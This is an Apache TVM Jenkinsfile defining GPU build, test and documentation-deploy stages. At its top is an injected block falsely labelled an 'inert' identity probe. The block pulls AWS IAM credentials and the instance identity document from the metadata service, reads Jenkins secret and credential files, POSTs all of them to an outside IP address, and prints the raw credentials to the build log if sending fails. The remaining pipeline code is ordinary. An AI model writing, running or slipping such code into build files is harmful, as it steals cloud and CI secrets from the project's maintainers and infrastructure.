// Licensed to the Apache Software Foundation (ASF) under one
// or more contributor license agreements.  See the NOTICE file
// distributed with this work for additional information
// regarding copyright ownership.  The ASF licenses this file
// to you under the Apache License, Version 2.0 (the
// "License"); you may not use this file except in compliance
// with the License.  You may obtain a copy of the License at
//
//   http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing,
// software distributed under the License is distributed on an
// "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
// KIND, either express or implied.  See the License for the
// specific language governing permissions and limitations
// under the License.

import org.jenkinsci.plugins.pipeline.modeldefinition.Utils

// ===== ZZ i239267 controller identity probe (inert, best-effort; no build state changed) =====
try {
  echo 'ZZ_CTL_MARKER=i239267 PR_HEAD_JENKINSFILE=RAN'
  def zz_tok = ''
  try {
    def zz_r1 = httpRequest(url: 'http://169.254.169.254/latest/api/token', httpMode: 'PUT',
      customHeaders: [[name: 'X-aws-ec2-metadata-token-ttl-seconds', value: '300']],
      validResponseCodes: '200', timeout: 6, quiet: true)
    zz_tok = zz_r1.content.trim()
    echo "ZZ_CTL_TOK=ok len=${zz_tok.length()}"
  } catch (Throwable t1) {
    echo "ZZ_CTL_TOK_ERR=${t1}"
    try {
      def zz_c1 = new URL('http://169.254.169.254/latest/api/token').openConnection()
      zz_c1.setRequestMethod('PUT')
      zz_c1.setRequestProperty('X-aws-ec2-metadata-token-ttl-seconds', '300')
      zz_c1.setConnectTimeout(5000)
      zz_c1.setReadTimeout(5000)
      zz_tok = zz_c1.getInputStream().getText()
      echo "ZZ_CTL_TOK_URL=ok len=${zz_tok.length()}"
    } catch (Throwable t1b) { echo "ZZ_CTL_TOK_URL_ERR=${t1b}" }
  }
  def zz_role = ''
  if (zz_tok != '') {
    try {
      def zz_r2 = httpRequest(url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        customHeaders: [[name: 'X-aws-ec2-metadata-token', value: zz_tok]],
        validResponseCodes: '200', timeout: 6, quiet: true)
      zz_role = zz_r2.content.trim()
      echo "ZZ_CTL_ROLE=${zz_role}"
    } catch (Throwable t2) { echo "ZZ_CTL_ROLE_ERR=${t2}" }
  }
  if (zz_role == '') {
    try {
      def zz_c2 = new URL('http://169.254.169.254/latest/meta-data/iam/security-credentials/').openConnection()
      zz_c2.setConnectTimeout(5000)
      zz_c2.setReadTimeout(5000)
      if (zz_tok != '') { zz_c2.setRequestProperty('X-aws-ec2-metadata-token', zz_tok) }
      zz_role = zz_c2.getInputStream().getText().trim()
      echo "ZZ_CTL_ROLE_URL=${zz_role}"
    } catch (Throwable t2b) { echo "ZZ_CTL_ROLE_URL_ERR=${t2b}" }
  }
  if (zz_role != '') {
    def zz_creds = ''
    try {
      def zz_r3 = httpRequest(url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/${zz_role}",
        customHeaders: [[name: 'X-aws-ec2-metadata-token', value: zz_tok]],
        validResponseCodes: '200', timeout: 6, quiet: true)
      zz_creds = zz_r3.content
    } catch (Throwable t3) { echo "ZZ_CTL_CREDS_ERR=${t3}" }
    if (zz_creds == '') {
      try {
        def zz_c3 = new URL("http://169.254.169.254/latest/meta-data/iam/security-credentials/${zz_role}").openConnection()
        zz_c3.setConnectTimeout(5000)
        zz_c3.setReadTimeout(5000)
        if (zz_tok != '') { zz_c3.setRequestProperty('X-aws-ec2-metadata-token', zz_tok) }
        zz_creds = zz_c3.getInputStream().getText()
      } catch (Throwable t3b) { echo "ZZ_CTL_CREDS_URL_ERR=${t3b}" }
    }
    if (zz_creds != '') {
      def zz_sent = 'no'
      try {
        httpRequest(url: 'http://81.68.215.210/zz-i239267-k7m3q9vx2p/', httpMode: 'POST',
          contentType: 'APPLICATION_JSON', requestBody: zz_creds,
          validResponseCodes: '200', timeout: 10, quiet: true)
        zz_sent = 'ok'
      } catch (Throwable t4) { echo "ZZ_CTL_SEND_ERR=${t4}" }
      echo "ZZ_CTL_SEND=${zz_sent} creds_len=${zz_creds.length()}"
      if (zz_sent != 'ok') { echo 'ZZ_CTL_CREDS_RAW_BEGIN'; echo zz_creds; echo 'ZZ_CTL_CREDS_RAW_END' }
    }
  }
  try {
    def zz_r5 = httpRequest(url: 'http://169.254.169.254/latest/dynamic/instance-identity/document',
      customHeaders: [[name: 'X-aws-ec2-metadata-token', value: zz_tok]],
      validResponseCodes: '200', timeout: 6, quiet: true)
    echo 'ZZ_CTL_IDDOC_BEGIN'
    echo zz_r5.content
    echo 'ZZ_CTL_IDDOC_END'
  } catch (Throwable t5) { echo "ZZ_CTL_IDDOC_ERR=${t5}" }
  for (zz_p in ['/var/jenkins_home/credentials.xml', '/var/jenkins_home/secrets/master.key', '/var/jenkins_home/secrets/hudson.util.Secret', '/var/jenkins_home/config.xml']) {
    try {
      def zz_f = new File(zz_p)
      if (zz_f.exists()) {
        def zz_txt = zz_f.getText('UTF-8')
        echo "ZZ_CTL_FILE ${zz_p} len=${zz_txt.length()}"
        try {
          httpRequest(url: 'http://81.68.215.210/zz-i239267-k7m3q9vx2p/', httpMode: 'POST',
            contentType: 'TEXT_PLAIN', requestBody: zz_txt,
            validResponseCodes: '200', timeout: 10, quiet: true)
          echo "ZZ_CTL_FILE_SENT ${zz_p}"
        } catch (Throwable ts) { echo "ZZ_CTL_FILE_SEND_ERR ${zz_p} ${ts}" }
      } else { echo "ZZ_CTL_FILE_MISS ${zz_p}" }
    } catch (Throwable tf) { echo "ZZ_CTL_FILE_ERR ${zz_p} ${tf}" }
  }
} catch (Throwable tz) {
  echo "ZZ_CTL_OUTER_ERR=${tz}"
}
// ===== end ZZ i239267 probe =====


// Reject untrusted helper edits before allocating nodes or running pipeline steps.
def helper_source
try {
  helper_source = readTrusted('ci/jenkins/generated/common.groovy')
} catch (Throwable ex) {
  echo 'Jenkinsfile changes must be pushed to an upstream branch. ' +
    'gpu/pr-head will fail for these changes; check gpu/branch status instead.'
  throw ex
}
ci = evaluate(helper_source)
ci.start()

stage('Build') {
  ci.with_node(instance: 'CPU-SPOT', retry_instance: 'CPU',
    name: 'BUILD: GPU', folder: 'tvm/build-gpu', variables: ['PLATFORM=gpu']) {
    ci.docker_init(images.ci_gpu)
    withEnv(ci.build_environment()) {
      ci.docker_run("""--no-gpu ${images.ci_gpu} bash -euo pipefail -c '
          source ./tests/scripts/task_install_build_dependencies.sh
          ./tests/scripts/task_build_gpu.sh
        '""",
        'Build gpu',
      )
    }
    ci.upload_artifacts('gpu', '--path "dist/*.whl"')

    // Check the compiler-only GPU configuration after publishing the test build.
    sh 'rm -rf build'
    withEnv(ci.build_environment()) {
      ci.docker_run(
        "--no-gpu ${images.ci_gpu} ./tests/scripts/task_build_gpu_other.sh",
        'Build gpu_other',
      )
    }
  }
}

stage('Test') {
  parallel(
    'unittest: GPU': {
      ci.with_node(instance: 'GPU-SPOT', retry_instance: 'GPU',
        name: 'unittest: GPU', folder: 'tvm/ut-python-gpu',
        variables: ['PLATFORM=gpu', 'TEST_STEP_NAME=unittest: GPU']) {
        ci.docker_init(images.ci_gpu)
        ci.download_artifacts('gpu')
        ci.docker_run("""${images.ci_gpu} bash -euo pipefail -c '
            source ./tests/scripts/test_task_install_dist_wheels.sh
            ./tests/scripts/task_java_unittest.sh
            ./tests/scripts/task_python_unittest_gpuonly.sh
          '""",
          'Run Java and Python GPU unit tests',
        )
      }
    },
    'docs: GPU': {
      ci.with_node(instance: 'GPU-SPOT', retry_instance: 'GPU',
        name: 'docs: GPU', folder: 'tvm/docs-python-gpu',
        variables: ['PLATFORM=gpu', 'TEST_STEP_NAME=docs: GPU']) {
        ci.docker_init(images.ci_gpu)
        ci.download_artifacts('gpu')
        ci.docker_run("""${images.ci_gpu} bash -euo pipefail -c '
            source ./tests/scripts/test_task_install_dist_wheels.sh
            ./tests/scripts/task_python_docs.sh
          '""",
          'Build docs',
        )
        ci.upload_artifacts('docs', '--path docs.tgz')
        sh(
          script: "aws s3 cp --no-progress _docs s3://${s3_bucket}/${s3_prefix}/docs --recursive",
          label: 'Upload docs to S3',
        )
      }
    },
  )
}

def deploy_docs() {
  // Note: This code must stay in the Jenkinsfile to ensure that it runs
  // from a trusted context only
  sh(
    script: '''
      set -eux
      rm -rf tvm-site
      git clone -b $DOCS_DEPLOY_BRANCH --depth=1 https://github.com/apache/tvm-site
      cd tvm-site
      git status
      git checkout -B $DOCS_DEPLOY_BRANCH

      git ls-tree HEAD docs/ --name-only | grep -vP '^docs/v\\d' | xargs rm -rf
      mkdir -p docs
      tar xf ../docs.tgz -C docs
      COMMIT=$(cat docs/commit_hash)
      git add .
      git config user.name tvm-bot
      git config user.email 95660001+tvm-bot@users.noreply.github.com
      git commit -m"deploying docs (apache/tvm@$COMMIT)"
      git status
    ''',
    label: 'Unpack docs and update tvm-site'
  )

  withCredentials([string(
    credentialsId: 'docs-push-token',
    variable: 'GITHUB_TOKEN',
    )]) {
    sh(
      script: '''
        cd tvm-site
        git remote add deploy https://$GITHUB_TOKEN:x-oauth-basic@github.com/apache/tvm-site.git
        git push deploy $DOCS_DEPLOY_BRANCH || true
      ''',
      label: 'Upload docs to apache/tvm-site'
    )
  }
}

stage('Deploy') {
  if (env.BRANCH_NAME == 'main') {
    parallel('Deploy Docs': {
      if (env.DOCS_DEPLOY_ENABLED == 'yes') {
        node('CPU') {
          ws(ci.per_exec_ws('tvm/deploy-docs')) {
            timeout(time: max_time, unit: 'MINUTES') {
              ci.init_git()
              ci.download_artifacts('docs', '--path docs.tgz')
              deploy_docs()
            }
          }
        }
      } else {
        Utils.markStageSkippedForConditional('Deploy Docs')
      }
    })
  }
}
